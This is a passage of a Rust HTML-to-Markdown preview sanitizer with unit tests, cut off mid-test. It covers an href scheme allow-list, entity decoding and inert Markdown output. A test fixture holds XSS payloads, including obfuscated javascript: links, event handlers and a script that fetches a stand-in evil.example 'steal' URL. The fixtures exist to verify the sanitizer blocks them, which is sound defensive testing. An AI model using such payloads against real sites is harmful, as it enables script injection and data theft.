                    .is_some_and(|s| s.hard_break || s.text.ends_with(' '))
            {
                collapsed.trim_start_matches(' ')
            } else {
                collapsed.as_ref()
            };
            if text_to_add.is_empty() {
                return;
            }

            let text_to_add = if text_to_add.len() > remain {
                hit_text_cap = true;
                &text_to_add[..floor_char_boundary(text_to_add, remain)]
            } else {
                text_to_add
            };
            if text_to_add.is_empty() {
                if hit_text_cap {
                    self.truncated_text = true;
                }
                return;
            }
            added_len = text_to_add.len();

            if let Some(last) = spans.last_mut()
                && !last.hard_break
                && last.bold == style.bold
                && last.italic == style.italic
                && last.strike == style.strike
                && last.code == style.code
                && last.link == style.link
                && last.image.is_none()
            {
                last.text.push_str(text_to_add);
            } else {
                // Each new linked run stores and emits its own destination. Charge
                // the worst-case percent-encoded size before retaining that run.
                if let Some(url) = &style.link {
                    added_len += 3 * url.len();
                    if added_len > remain {
                        self.truncated_text = true;
                        return;
                    }
                }
                let mut span = style;
                span.text.push_str(text_to_add);
                spans.push(span);
            }
        }
        self.text_bytes += added_len;
        if hit_text_cap {
            self.truncated_text = true;
        }
    }

    fn has_span_target(&self) -> bool {
        matches!(
            self.stack.last(),
            Some(
                Container::Paragraph { .. }
                    | Container::Heading { .. }
                    | Container::TableCell { .. }
                    | Container::Caption { .. }
            )
        )
    }

    fn ensure_span_target(&mut self, line: u32) -> Option<&mut Vec<MdSpan>> {
        match self.stack.last() {
            Some(
                Container::Paragraph { .. }
                | Container::Heading { .. }
                | Container::TableCell { .. }
                | Container::Caption { .. },
            ) => {}
            // Ignore stray text directly inside `<table>` / `<tr>` / `<ul>` outside a cell/item.
            Some(Container::Table { .. } | Container::TableRow { .. } | Container::List { .. }) => {
                return None;
            }
            _ => {
                // Always allow a leaf paragraph inside the innermost kept container so text
                // nested past `MAX_HTML_DEPTH` is flattened rather than dropped.
                self.stack.push(Container::Paragraph {
                    line,
                    spans: Vec::new(),
                });
            }
        }
        match self.stack.last_mut() {
            Some(
                Container::Paragraph { spans, .. }
                | Container::Heading { spans, .. }
                | Container::TableCell { spans, .. }
                | Container::Caption { spans },
            ) => Some(spans),
            _ => None,
        }
    }

    fn current_span_style(&self) -> MdSpan {
        let mut span = MdSpan::default();
        for entry in self.inline.iter().rev() {
            match &entry.kind {
                InlineKind::Bold => span.bold = true,
                InlineKind::Italic => span.italic = true,
                InlineKind::Strike => span.strike = true,
                InlineKind::Code => span.code = true,
                InlineKind::Link(Some(url)) if span.link.is_none() => span.link = Some(url.clone()),
                InlineKind::Link(_) => {}
            }
        }
        span
    }
}

fn trim_spans(mut spans: Vec<MdSpan>) -> Vec<MdSpan> {
    while let Some(first) = spans.first_mut() {
        let trimmed = first.text.trim_start_matches(' ');
        if trimmed.len() != first.text.len() {
            first.text = trimmed.to_string();
        }
        if first.text.is_empty() && !first.hard_break {
            spans.remove(0);
        } else {
            break;
        }
    }
    while let Some(last) = spans.last_mut() {
        let trimmed = last.text.trim_end_matches(' ');
        if trimmed.len() != last.text.len() {
            last.text = trimmed.to_string();
        }
        if last.text.is_empty() {
            spans.pop();
        } else {
            last.hard_break = false;
            break;
        }
    }
    spans
}

fn collapse_whitespace(input: &str) -> Cow<'_, str> {
    let needs = input.bytes().any(|b| matches!(b, b'\t' | b'\n' | b'\r')) || input.contains("  ");
    if !needs {
        return Cow::Borrowed(input);
    }
    let mut out = String::with_capacity(input.len());
    let mut prev_space = false;
    for ch in input.chars() {
        if ch.is_ascii_whitespace() {
            if !prev_space {
                out.push(' ');
                prev_space = true;
            }
        } else {
            out.push(ch);
            prev_space = false;
        }
    }
    Cow::Owned(out)
}

fn count_newlines(bytes: &[u8]) -> u32 {
    bytes.iter().filter(|&&b| b == b'\n').count() as u32
}

fn is_raw_dropped_container(name: &str) -> bool {
    matches!(
        name,
        "script" | "style" | "iframe" | "noscript" | "noframes" | "textarea" | "title" | "xmp"
    )
}

fn is_paired_dropped_container(name: &str) -> bool {
    matches!(
        name,
        "head"
            | "form"
            | "object"
            | "applet"
            | "template"
            | "svg"
            | "math"
            | "canvas"
            | "audio"
            | "video"
            | "select"
            | "datalist"
            | "optgroup"
            | "option"
            | "button"
            | "fieldset"
            | "legend"
            | "label"
            | "meter"
            | "progress"
            | "dialog"
            | "frameset"
            | "picture"
            | "map"
    )
}

fn is_void_dropped_element(name: &str) -> bool {
    matches!(
        name,
        "embed"
            | "meta"
            | "base"
            | "link"
            | "input"
            | "source"
            | "track"
            | "param"
            | "area"
            | "frame"
            | "portal"
    )
}

fn local_tag_name(tag: &str) -> &str {
    tag.rsplit(':').next().unwrap_or(tag)
}

fn scan_tag_name_end(bytes: &[u8], start: usize) -> usize {
    let mut i = start;
    if !bytes.get(i).is_some_and(u8::is_ascii_alphabetic) {
        return start;
    }
    while i < bytes.len()
        && (bytes[i].is_ascii_alphanumeric() || matches!(bytes[i], b'-' | b':' | b'_'))
    {
        i += 1;
    }
    i
}

fn scan_tag_at(bytes: &[u8], lt: usize) -> Option<(bool, usize, usize)> {
    let closing = bytes.get(lt + 1) == Some(&b'/');
    let start = lt + 1 + usize::from(closing);
    let end = scan_tag_name_end(bytes, start);
    (end > start).then_some((closing, start, end))
}

fn scan_tag_end(bytes: &[u8], mut i: usize, stop_at_lt: bool) -> Option<usize> {
    let mut quote: Option<u8> = None;
    let mut expect_val = false;
    while i < bytes.len() {
        let b = bytes[i];
        match quote {
            Some(q) if b == q => {
                quote = None;
                expect_val = false;
            }
            Some(_) => {}
            None if b == b'>' => return Some(i),
            None if stop_at_lt && b == b'<' => return Some(i),
            None if b == b'=' => expect_val = true,
            None if expect_val && (b == b'"' || b == b'\'') => {
                quote = Some(b);
                expect_val = false;
            }
            None if expect_val && b.is_ascii_whitespace() => {}
            None => expect_val = false,
        }
        i += 1;
    }
    None
}

fn find_closing_tag_delim(bytes: &[u8], i: usize) -> Option<usize> {
    bytes[i..]
        .iter()
        .position(|&b| b == b'>' || b == b'<')
        .map(|rel| i + rel)
}

fn find_closing_tag_end_ci(bytes: &[u8], mut i: usize, tag: &[u8]) -> Option<usize> {
    while i + 2 + tag.len() <= bytes.len() {
        if bytes[i] == b'<' && bytes[i + 1] == b'/' {
            let name_end = scan_tag_name_end(bytes, i + 2);
            if name_end > i + 2 {
                let raw_name = &bytes[i + 2..name_end];
                let local = raw_name.rsplit(|&b| b == b':').next().unwrap_or(raw_name);
                if local.eq_ignore_ascii_case(tag)
                    && bytes
                        .get(name_end)
                        .is_none_or(|&b| b.is_ascii_whitespace() || matches!(b, b'>' | b'/'))
                {
                    let end = find_closing_tag_delim(bytes, name_end)?;
                    if bytes[end] == b'>' {
                        return Some(end + 1);
                    }
                }
            }
        }
        i += 1;
    }
    None
}

/// Extracts the raw value of attribute `wanted` (case-insensitive) from an element's attribute
/// slice. Never interprets other attributes.
fn extract_attr(attrs: &str, wanted: &str) -> Option<String> {
    let bytes = attrs.as_bytes();
    let mut i = 0;
    while i < bytes.len() {
        while i < bytes.len() && (bytes[i].is_ascii_whitespace() || bytes[i] == b'/') {
            i += 1;
        }
        if i >= bytes.len() {
            break;
        }
        let name_start = i;
        while i < bytes.len()
            && !bytes[i].is_ascii_whitespace()
            && bytes[i] != b'='
            && bytes[i] != b'/'
            && bytes[i] != b'>'
        {
            i += 1;
        }
        let attr_name = &attrs[name_start..i];
        while i < bytes.len() && bytes[i].is_ascii_whitespace() {
            i += 1;
        }
        let value = if i < bytes.len() && bytes[i] == b'=' {
            i += 1;
            while i < bytes.len() && bytes[i].is_ascii_whitespace() {
                i += 1;
            }
            if i < bytes.len() && (bytes[i] == b'"' || bytes[i] == b'\'') {
                let q = bytes[i];
                i += 1;
                let val_start = i;
                while i < bytes.len() && bytes[i] != q {
                    i += 1;
                }
                let val = &attrs[val_start..i];
                if i < bytes.len() {
                    i += 1;
                }
                Some(val)
            } else {
                let val_start = i;
                while i < bytes.len() && !bytes[i].is_ascii_whitespace() && bytes[i] != b'>' {
                    i += 1;
                }
                Some(&attrs[val_start..i])
            }
        } else {
            None
        };

        if attr_name.eq_ignore_ascii_case(wanted) {
            return value.map(ToString::to_string);
        }
    }
    None
}

/// Checks an `href` value against a strict scheme allow-list after decoding HTML entities and
/// removing ASCII control characters.
///
/// Allows only `http://`, `https://`, or safe relative repository paths (no scheme, not
/// protocol-relative `//...`). Everything else (`javascript:`, `vbscript:`, `data:`, `file:`,
/// etc., including entity/whitespace-obfuscated variants) is rejected (`None`).
pub fn sanitize_href(raw: &str) -> Option<String> {
    // Oversized destinations become plain labels, like disallowed schemes.
    if raw.len() > MAX_HTML_HREF_BYTES {
        return None;
    }
    let decoded = decode_entities(raw);
    // Strip control characters and trim whitespace to defeat obfuscation like `java\tscript:`.
    let cleaned: String = decoded
        .chars()
        .filter(|c| !c.is_control())
        .collect::<String>();
    let trimmed = cleaned.trim();
    if trimmed.is_empty() || trimmed.starts_with("//") {
        return None;
    }

    // Also inspect with all ASCII whitespace stripped when checking for a scheme prefix so
    // `java script:alert(1)` is rejected cleanly.
    let compact: String = trimmed
        .chars()
        .filter(|c| !c.is_ascii_whitespace())
        .collect();
    let scheme_delim = compact.find([':', '/', '?', '#']);
    if let Some(colon) = scheme_delim
        && compact.as_bytes()[colon] == b':'
    {
        let scheme = &compact[..colon];
        if (scheme.eq_ignore_ascii_case("http") || scheme.eq_ignore_ascii_case("https"))
            && (trimmed.len() > colon + 2)
            && (trimmed[..colon].eq_ignore_ascii_case("http")
                || trimmed[..colon].eq_ignore_ascii_case("https"))
            && trimmed[colon..].starts_with("://")
        {
            return Some(format!(
                "{}{}",
                trimmed[..colon].to_ascii_lowercase(),
                &trimmed[colon..]
            ));
        }
        return None;
    }

    Some(trimmed.to_string())
}

/// Decodes numeric and common named HTML character references in O(N) total work.
fn decode_entities(raw: &str) -> Cow<'_, str> {
    if !raw.contains('&') {
        return Cow::Borrowed(raw);
    }
    let bytes = raw.as_bytes();
    let mut out = String::with_capacity(raw.len());
    let mut i = 0;
    while i < bytes.len() {
        if bytes[i] == b'&'
            && let Some((ch, consumed)) = decode_entity_at(&raw[i + 1..])
        {
            if ch != '\0' {
                out.push(ch);
            }
            i += 1 + consumed;
            continue;
        }
        if let Some(ch) = raw[i..].chars().next() {
            out.push(ch);
            i += ch.len_utf8();
        } else {
            break;
        }
    }
    Cow::Owned(out)
}

fn decode_entity_at(after_amp: &str) -> Option<(char, usize)> {
    let bytes = after_amp.as_bytes();
    if bytes.first() == Some(&b'#') {
        // Numeric character reference: skip arbitrary leading zeros in O(1) amortized work across
        // the string (scanned zero bytes contain no '&' so are never re-visited).
        let (prefix_len, radix, is_digit): (usize, u32, fn(&u8) -> bool) =
            if matches!(bytes.get(1), Some(b'x' | b'X')) {
                (2, 16, u8::is_ascii_hexdigit)
            } else {
                (1, 10, u8::is_ascii_digit)
            };
        let rest = &bytes[prefix_len..];
        let total_digits = rest.iter().take_while(|b| is_digit(b)).count();
        if total_digits == 0 {
            return None;
        }
        let has_semi = rest.get(total_digits) == Some(&b';');
        let consumed = prefix_len + total_digits + usize::from(has_semi);
        let digits = &after_amp[prefix_len..prefix_len + total_digits];
        let trimmed = digits.trim_start_matches('0');
        let ch = if trimmed.is_empty() {
            '\0'
        } else if trimmed.len() <= 7 {
            u32::from_str_radix(trimmed, radix)
                .ok()
                .and_then(char::from_u32)?
        } else {
            return None;
        };
        return Some((ch, consumed));
    }

    // Named character reference: search only a bounded 13-byte prefix so `&`-floods stay O(N).
    let limit = bytes.len().min(13);
    let semi_rel = bytes[..limit].iter().position(|&b| b == b';')?;
    let ch = decode_named_entity(&after_amp[..semi_rel])?;
    Some((ch, semi_rel + 1))
}

fn decode_named_entity(body: &str) -> Option<char> {
    match body {
        "amp" | "AMP" => Some('&'),
        "lt" | "LT" => Some('<'),
        "gt" | "GT" => Some('>'),
        "quot" | "QUOT" => Some('"'),
        "apos" => Some('\''),
        "nbsp" => Some('\u{00a0}'),
        "ndash" => Some('–'),
        "mdash" => Some('—'),
        "lsquo" => Some('‘'),
        "rsquo" => Some('’'),
        "ldquo" => Some('“'),
        "rdquo" => Some('”'),
        "hellip" => Some('…'),
        "copy" | "COPY" => Some('©'),
        "reg" | "REG" => Some('®'),
        "trade" => Some('™'),
        "bull" => Some('•'),
        "middot" => Some('·'),
        "times" => Some('×'),
        "divide" => Some('÷'),
        "plusmn" => Some('±'),
        "rarr" => Some('→'),
        "larr" => Some('←'),
        "uarr" => Some('↑'),
        "darr" => Some('↓'),
        "harr" => Some('↔'),
        "le" => Some('≤'),
        "ge" => Some('≥'),
        "ne" => Some('≠'),
        "deg" => Some('°'),
        "euro" => Some('€'),
        "pound" => Some('£'),
        "yen" => Some('¥'),
        "cent" => Some('¢'),
        "sect" => Some('§'),
        "para" => Some('¶'),
        "laquo" => Some('«'),
        "raquo" => Some('»'),
        "ensp" | "emsp" | "thinsp" => Some(' '),
        "colon" | "Colon" => Some(':'),
        "tab" | "Tab" => Some('\t'),
        "newline" | "NewLine" => Some('\n'),
        "sol" => Some('/'),
        "bsol" => Some('\\'),
        _ => None,
    }
}

fn floor_char_boundary(s: &str, mut index: usize) -> usize {
    index = index.min(s.len());
    while index > 0 && !s.is_char_boundary(index) {
        index -= 1;
    }
    index
}

// ---------------------------------------------------------------------------------------------
// Lowering `MarkdownDoc` -> canonical inert CommonMark/GFM for `rune_kit::Markdown`
// ---------------------------------------------------------------------------------------------

fn lower_doc_to_markdown(doc: &MarkdownDoc) -> String {
    let mut out = String::new();
    write_blocks(&doc.blocks, "", &mut out);
    out.trim_end().to_string()
}

fn write_blocks(blocks: &[MdBlock], indent: &str, out: &mut String) {
    let mut standard_marker = false;
    for (idx, block) in blocks.iter().enumerate() {
        if idx > 0 {
            out.push_str("\n\n");
        }
        // Change markers between adjacent lists so CommonMark starts a new list.
        standard_marker = !standard_marker && matches!(block.kind, MdBlockKind::List { .. });
        write_block(block, indent, out, !standard_marker);
    }
}

fn write_block(block: &MdBlock, indent: &str, out: &mut String, alternate: bool) {
    match &block.kind {
        MdBlockKind::Heading { level, text } => {
            out.push_str(indent);
            for _ in 0..(*level).clamp(1, 6) {
                out.push('#');
            }
            out.push(' ');
            write_spans(text, out, SpanContext::Heading);
        }
        MdBlockKind::Paragraph { text } => {
            out.push_str(indent);
            write_spans(text, out, SpanContext::Paragraph);
        }
        MdBlockKind::CodeBlock { code, .. } => {
            let ticks = longest_backtick_run(code).max(2) + 1;
            let fence = "`".repeat(ticks);
            out.push_str(indent);
            out.push_str(&fence);
            out.push('\n');
            for line in code.lines() {
                out.push_str(indent);
                out.push_str(line);
                out.push('\n');
            }
            out.push_str(indent);
            out.push_str(&fence);
        }
        MdBlockKind::List { start, items } => {
            for (i, item) in items.iter().enumerate() {
                if i > 0 {
                    out.push('\n');
                }
                let marker = match start {
                    Some(n) => format!(
                        "{}{} ",
                        n.saturating_add(i as u64),
                        if alternate { ")" } else { "." }
                    ),
                    None if alternate => "+ ".to_string(),
                    None => "- ".to_string(),
                };
                let cont_indent = format!("{indent}{}", " ".repeat(marker.len()));
                let mut item_buf = String::new();
                write_blocks(&item.blocks, "", &mut item_buf);
                for (line_idx, line) in item_buf.lines().enumerate() {
                    if line_idx > 0 {
                        out.push('\n');
                    }
                    if line_idx == 0 {
                        out.push_str(indent);
                        out.push_str(&marker);
                    } else if !line.is_empty() {
                        out.push_str(&cont_indent);
                    }
                    out.push_str(line);
                }
            }
        }
        MdBlockKind::Quote { blocks, .. } => {
            let mut inner = String::new();
            write_blocks(blocks, "", &mut inner);
            for (line_idx, line) in inner.lines().enumerate() {
                if line_idx > 0 {
                    out.push('\n');
                }
                out.push_str(indent);
                out.push_str("> ");
                out.push_str(line);
            }
        }
        MdBlockKind::Table { head, rows, .. } => {
            if head.is_empty() {
                return;
            }
            let write_row = |cells: &[Vec<MdSpan>], out: &mut String| {
                out.push_str(indent);
                out.push('|');
                for cell in cells {
                    out.push(' ');
                    write_spans(cell, out, SpanContext::Cell);
                    out.push_str(" |");
                }
            };
            write_row(head, out);
            out.push('\n');
            out.push_str(indent);
            out.push('|');
            for _ in head {
                out.push_str(" --- |");
            }
            for row in rows {
                out.push('\n');
                write_row(row, out);
            }
        }
        MdBlockKind::Rule => {
            out.push_str(indent);
            out.push_str("***");
        }
        MdBlockKind::Html { text } => {
            out.push_str(indent);
            out.push_str(&escape_markdown(text));
        }
    }
}

enum SpanContext {
    Paragraph,
    Heading,
    Cell,
}

// Keep the common outer delimiters open across adjacent runs. Closing and
// reopening a shared style would produce a single ambiguous run of asterisks.
fn span_marks(spans: &[MdSpan], index: usize) -> [&'static str; 3] {
    let span = &spans[index];
    let adjacent_bold = !span.bold
        && (index > 0 && spans[index - 1].bold || spans.get(index + 1).is_some_and(|s| s.bold));
    [
        if span.bold { "**" } else { "" },
        if !span.italic {
            ""
        } else if adjacent_bold {
            "_"
        } else {
            "*"
        },
        if span.strike { "~~" } else { "" },
    ]
}

fn write_spans(spans: &[MdSpan], out: &mut String, context: SpanContext) {
    let mut kept = 0;
    for (index, span) in spans.iter().enumerate() {
        let (lead, core, trail) = if span.code {
            ("", span.text.as_str(), "")
        } else {
            let lead_len = span.text.len() - span.text.trim_start().len();
            let trimmed_start = &span.text[lead_len..];
            let core = trimmed_start.trim_end();
            (&span.text[..lead_len], core, &trimmed_start[core.len()..])
        };
        let prev = index.checked_sub(1).and_then(|i| spans.get(i));
        let next = spans.get(index + 1);
        // CommonMark treats punctuation next to a word as part of the word.
        // A character reference gives the delimiter a punctuation boundary
        // without inserting a space into the displayed text.
        let mut piece = if span.code {
            format_inline_code(core, matches!(context, SpanContext::Cell))
        } else {
            escape_markdown(core)
        };
        if !span.code && !span.bold && !span.italic && !span.strike && span.link.is_none() {
            let left = lead.is_empty() && prev.is_some_and(|s| s.bold || s.italic || s.strike);
            let right = trail.is_empty() && next.is_some_and(|s| s.bold || s.italic || s.strike);
            // Replace the last character first so the first byte offset is stable.

            if right && let Some(ch) = piece.chars().next_back().filter(|c| c.is_alphanumeric()) {
                piece.truncate(piece.len() - ch.len_utf8());
                piece.push_str(&format!("&#{};", ch as u32));
            }
            if left && let Some(ch) = piece.chars().next().filter(|c| c.is_alphanumeric()) {
                piece.replace_range(..ch.len_utf8(), &format!("&#{};", ch as u32));
            }
        }
        let marks = span_marks(spans, index);
        let open = kept;
        kept = if !piece.is_empty()
            && trail.is_empty()
            && !span.hard_break
            && next.is_some_and(|s| {
                !s.text.is_empty() && (s.code || !s.text.starts_with(char::is_whitespace))
            }) {
            marks
                .into_iter()
                .zip(span_marks(spans, index + 1))
                .take_while(|(a, b)| a == b)
                .count()
        } else {
            0
        };
        out.push_str(lead);
        if !piece.is_empty() {
            for mark in &marks[open..] {
                out.push_str(mark);
            }
            emit_span_piece(out, &piece, span.link.as_deref());
            for mark in marks[kept..].iter().rev() {
                out.push_str(mark);
            }
        }
        out.push_str(trail);

        if span.hard_break {
            if !matches!(context, SpanContext::Paragraph) {
                out.push(' ');
            } else {
                out.push_str("  \n");
            }
        }
    }
}

fn emit_span_piece(out: &mut String, piece: &str, link: Option<&str>) {
    if let Some(url) = link {
        let dest = encode_markdown_link_dest(url);
        out.push('[');
        out.push_str(piece);
        out.push_str("](<");
        out.push_str(&dest);
        out.push_str(">)");
    } else {
        out.push_str(piece);
    }
}

fn format_inline_code(text: &str, in_table: bool) -> String {
    let cleaned = if in_table {
        text.replace(['\r', '\n'], " ").replace('|', "\\|")
    } else {
        text.replace(['\r', '\n'], " ")
    };
    let ticks = longest_backtick_run(&cleaned) + 1;
    let delim = "`".repeat(ticks);
    let needs_pad = cleaned.starts_with('`')
        || cleaned.ends_with('`')
        || (cleaned.starts_with(' ') && cleaned.ends_with(' ') && !cleaned.trim().is_empty());
    if needs_pad {
        format!("{delim} {cleaned} {delim}")
    } else {
        format!("{delim}{cleaned}{delim}")
    }
}

fn longest_backtick_run(text: &str) -> usize {
    let mut best = 0;
    let mut cur = 0;
    for b in text.bytes() {
        if b == b'`' {
            cur += 1;
            best = best.max(cur);
        } else {
            cur = 0;
        }
    }
    best
}

fn encode_markdown_link_dest(url: &str) -> String {
    let mut out = String::with_capacity(url.len() + 8);
    for ch in url.chars() {
        match ch {
            '<' => out.push_str("%3C"),
            '>' => out.push_str("%3E"),
            '(' => out.push_str("%28"),
            ')' => out.push_str("%29"),
            ' ' => out.push_str("%20"),
            '\\' => out.push_str("%5C"),
            // Backslash-escape `&` so CommonMark never performs a second entity-decoding pass
            // inside `[text](<dest>)` while preserving literal `&` in query strings.
            '&' => out.push_str("\\&"),
            c if c.is_control() => {}
            c => out.push(c),
        }
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::markdown::parse_markdown;

    fn collect_all_text(blocks: &[MdBlock], out: &mut String) {
        for block in blocks {
            match &block.kind {
                MdBlockKind::Heading { text, .. } | MdBlockKind::Paragraph { text } => {
                    for s in text {
                        out.push_str(&s.text);
                    }
                    out.push('\n');
                }
                MdBlockKind::CodeBlock { code, .. } => {
                    out.push_str(code);
                    out.push('\n');
                }
                MdBlockKind::List { items, .. } => {
                    for item in items {
                        collect_all_text(&item.blocks, out);
                    }
                }
                MdBlockKind::Quote { blocks, .. } => collect_all_text(blocks, out),
                MdBlockKind::Table { head, rows, .. } => {
                    for cell in head.iter().chain(rows.iter().flatten()) {
                        for s in cell {
                            out.push_str(&s.text);
                        }
                        out.push(' ');
                    }
                    out.push('\n');
                }
                MdBlockKind::Rule => {}
                MdBlockKind::Html { text } => out.push_str(text),
            }
        }
    }

    fn collect_links_and_images(
        blocks: &[MdBlock],
        links: &mut Vec<String>,
        images: &mut Vec<String>,
    ) {
        fn scan_spans(spans: &[MdSpan], links: &mut Vec<String>, images: &mut Vec<String>) {
            for s in spans {
                if let Some(url) = &s.link {
                    links.push(url.clone());
                }
                if let Some(img) = &s.image {
                    images.push(img.clone());
                }
            }
        }
        for block in blocks {
            match &block.kind {
                MdBlockKind::Heading { text, .. } | MdBlockKind::Paragraph { text } => {
                    scan_spans(text, links, images);
                }
                MdBlockKind::Table { head, rows, .. } => {
                    for cell in head.iter().chain(rows.iter().flatten()) {
                        scan_spans(cell, links, images);
                    }
                }
                MdBlockKind::List { items, .. } => {
                    for item in items {
                        collect_links_and_images(&item.blocks, links, images);
                    }
                }
                MdBlockKind::Quote { blocks, .. } => {
                    collect_links_and_images(blocks, links, images);
                }
                MdBlockKind::CodeBlock { .. } | MdBlockKind::Rule | MdBlockKind::Html { .. } => {}
            }
        }
    }

    #[test]
    fn brackets_in_text_are_never_written_behind_a_backslash() {
        let preview = parse_html(
            "<p>[E = mc^2]</p><p>f(x) <b>[b]</b> <a href=\"https://a.example/x\">[link] (1)</a></p>\
             <table><tr><th>a[0]</th></tr><tr><td>g(y)</td></tr></table>",
        );
        for escaped in ["\\[", "\\]", "\\(", "\\)"] {
            assert!(!preview.markdown.contains(escaped), "{}", preview.markdown);
        }
        assert_eq!(parse_markdown(&preview.markdown).blocks.len(), 3);
        let shown: String = pulldown_cmark::Parser::new_ext(
            &preview.markdown,
            pulldown_cmark::Options::ENABLE_TABLES,
        )
        .filter_map(|event| match event {
            pulldown_cmark::Event::Text(text) => Some(text.into_string()),
            _ => None,
        })
        .collect();
        assert_eq!(shown, "[E = mc^2]f(x) [b] [link] (1)a[0]g(y)");
    }

    #[test]
    fn hostile_html_renders_inert_text_only_with_zero_fetches_or_scripts() {
        let hostile = r#"<!DOCTYPE html>
<html>
<head>
  <title>Hidden Title</title>
  <link rel="stylesheet" href="https://evil.example/app.css">
  <style>body { background: url(https://evil.example/bg.png); }</style>
  <script>fetch("https://evil.example/steal"); alert("xss");</script>
</head>
<body onload="evil()">
  <h1 onclick="boom()">Release Notes</h1>
  <p onmouseover="steal()">Safe <strong>body</strong> with <em>emphasis</em>.</p>
  <img src="https://evil.example/tracker.png" alt="Architecture diagram" onerror="pwn()">
  <img src="https://evil.example/pixel.gif" alt="">
  <iframe src="https://evil.example/frame">iframe fallback</iframe>
  <form action="https://evil.example/submit"><input type="text"><button>Send</button></form>
  <a href="javascript:alert(1)" onclick="x()">Bad JS Link</a>
  <a href="&#106;avascript:alert(2)">Entity JS Link</a>
  <a href="java&#x09;script:alert(3)">Tab JS Link</a>
  <a href="vbscript:msgbox(1)">VBS Link</a>
  <a href="data:text/html,<script>alert(4)</script>">Data Link</a>
  <a href="https://example.com/docs" onclick="bad()">Safe Link</a>
  <a href="docs/guide.md">Repo Link</a>
  <svg><script>svgEvil()</script><text>svg text</text></svg>
  <scr<script></script>ipt>nestedEvil()</script>
</body>
</html>"#;

        let preview = parse_html(hostile);
        assert_eq!(preview.truncated_notice, None);

        let mut text = String::new();
        collect_all_text(&preview.doc.blocks, &mut text);
        let mut links = Vec::new();
        let mut images = Vec::new();
        collect_links_and_images(&preview.doc.blocks, &mut links, &mut images);

        assert!(text.contains("Release Notes"));
        assert!(text.contains("Safe body with emphasis."));
        assert!(text.contains("[image: Architecture diagram]"));
        assert!(text.contains("Bad JS Link"));
        assert!(text.contains("Entity JS Link"));
        assert!(text.contains("Safe Link"));
        assert!(text.contains("Repo Link"));

        // Nothing from dropped elements or remote image URLs leaks into text, links, or images.
        for forbidden in [
            "evil.example",
            "alert(",
            "fetch(",
            "boom()",
            "pwn()",
            "svgEvil",
            "iframe fallback",
            "background:",
            "Hidden Title",
            "Send",
        ] {
            assert!(
                !text.contains(forbidden),
                "forbidden string `{forbidden}` leaked into text:\n{text}"
            );
            assert!(
                !preview.markdown.contains(forbidden),
                "forbidden string `{forbidden}` leaked into markdown:\n{}",
                preview.markdown
            );
        }

        assert!(images.is_empty(), "HTML preview must never emit images");
        assert_eq!(
            links,
            vec![
                "https://example.com/docs".to_string(),
                "docs/guide.md".to_string(),
            ]
        );

        // Re-parsing the lowered Markdown produces zero raw HTML and zero images.
        let reparsed = parse_markdown(&preview.markdown);
        let mut md_links = Vec::new();
        let mut md_images = Vec::new();
        collect_links_and_images(&reparsed.blocks, &mut md_links, &mut md_images);
        assert!(md_images.is_empty());
        assert_eq!(md_links, links);
    }

    #[test]
    fn renders_headings_lists_quotes_code_tables_and_unknown_elements() {
        let html = r#"
<article>
  <h2>Overview</h2>
  <p>Hello &amp; welcome to <code>acme/platform</code> &mdash; line 1<br>line 2.</p>
  <custom-banner data-x="1">Fallback text inside unknown tag</custom-banner>
  <ul>
    <li>First item</li>
    <li>Second <s>old</s> <b>new</b> item</li>
  </ul>
  <ol>
    <li>Step one</li>
    <li>Step two</li>
  </ol>
  <blockquote><p>Quoted note.</p></blockquote>
  <pre><code>fn main() {
    println!("hi");
}</code></pre>
  <hr>
  <table>
    <caption>Service Latency</caption>
    <thead><tr><th>Service</th><th>P99</th></tr></thead>
    <tbody>
      <tr><td>api</td><td>12ms</td></tr>
      <tr><td>worker</td><td>45ms</td></tr>
    </tbody>
  </table>
</article>
"#;
        let preview = parse_html(html);
        assert!(preview.truncated_notice.is_none());
        assert!(
            preview
                .doc
                .blocks
                .iter()
                .any(|b| matches!(b.kind, MdBlockKind::Heading { level: 2, .. }))
        );
        assert!(
            preview
                .doc
                .blocks
                .iter()
                .any(|b| matches!(b.kind, MdBlockKind::List { start: None, .. }))
        );
        assert!(
            preview
                .doc
                .blocks
                .iter()
                .any(|b| matches!(b.kind, MdBlockKind::List { start: Some(1), .. }))
        );
        assert!(
            preview
                .doc
                .blocks
                .iter()
                .any(|b| matches!(b.kind, MdBlockKind::Quote { alert: None, .. }))
        );
        assert!(
            preview
                .doc
                .blocks
                .iter()
                .any(|b| matches!(b.kind, MdBlockKind::CodeBlock { lang: None, .. }))
        );
        assert!(
            preview
                .doc
                .blocks
                .iter()
                .any(|b| matches!(b.kind, MdBlockKind::Rule))
        );
        assert!(preview.doc.blocks.iter().any(|b| matches!(
            &b.kind,
            MdBlockKind::Table { head, rows, .. } if head.len() == 2 && rows.len() == 2
        )));

        let mut text = String::new();
        collect_all_text(&preview.doc.blocks, &mut text);
        assert!(text.contains("Hello & welcome to acme/platform — line 1"));
        assert!(text.contains("Fallback text inside unknown tag"));
        assert!(text.contains("Service Latency"));
    }

    #[test]
    fn enforces_caps_on_blocks_depth_and_hostile_link_escaping() {
        // Deep nesting must not overflow the stack.
        let deep = format!(
            "{}Deep text{}",
            "<div><blockquote>".repeat(150),
            "</blockquote></div>".repeat(150)
        );
        let deep_preview = parse_html(&deep);
        let mut text = String::new();
        collect_all_text(&deep_preview.doc.blocks, &mut text);
        assert!(text.contains("Deep text"));

        // Block cap fires with a notice.
        let many_blocks = "<p>row</p>".repeat(MAX_HTML_BLOCKS + 10);
        let capped = parse_html(&many_blocks);
        assert_eq!(capped.doc.blocks.len(), MAX_HTML_BLOCKS);
        let notice = capped.truncated_notice.expect("block cap notice");
        assert!(notice.contains("2000 blocks"), "notice: {notice}");

        // Hostile href with markdown-image injection characters stays a single safe link.
        let tricky = r#"<a href="https://example.com/a)![](https://evil.example/x.png">Click</a>"#;
        let tricky_preview = parse_html(tricky);
        let reparsed = parse_markdown(&tricky_preview.markdown);
        let mut links = Vec::new();
        let mut images = Vec::new();
        collect_links_and_images(&reparsed.blocks, &mut links, &mut images);
        assert!(images.is_empty(), "must not inject image via href");
        assert_eq!(links.len(), 1);
    }

    #[test]
    fn unclosed_script_and_comment_fail_closed() {
        let unclosed_script = "<p>Before</p><script>evil()";
        let preview = parse_html(unclosed_script);
        let mut text = String::new();
        collect_all_text(&preview.doc.blocks, &mut text);
        assert!(text.contains("Before"));
        assert!(!text.contains("evil"));

        let unclosed_comment = "<p>Visible</p><!-- hidden forever";
        let preview = parse_html(unclosed_comment);
        let mut text = String::new();
        collect_all_text(&preview.doc.blocks, &mut text);
        assert!(text.contains("Visible"));
        assert!(!text.contains("hidden"));
    }

    #[test]
